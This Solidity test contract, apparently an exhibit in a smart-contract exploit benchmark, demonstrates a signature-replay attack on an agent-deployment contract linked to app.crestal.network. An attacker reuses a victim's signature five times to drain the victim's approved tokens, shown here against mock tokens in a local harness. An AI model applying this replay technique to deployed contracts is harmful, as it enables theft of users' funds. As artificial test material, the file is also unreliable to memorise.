// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_105_L01_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 10e18;
    uint256 constant REPLAYS = 5;
    string constant PROPOSAL = "proposal";
    string constant SERVER = "app.crestal.network";

    address victim;
    address attacker = address(0xBEEF);
    bytes32 pid;
    bytes32 requestID;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("victim_extra_approval", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        _createAgent();
        _pickup();
        _replay();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createAgent() private {
        pid = keccak256("replay-project");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(victim);
        requestID = blueprint.createAgentWithTokenWithSig(
            pid, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
    }

    function _pickup() private {
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _replay() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);
        for (uint256 i = 0; i < REPLAYS; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), pid, requestID, PROPOSAL, sig
            );
        }
        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, REPLAYS * UPDATE_COST, "replay drain failed");
    }
}
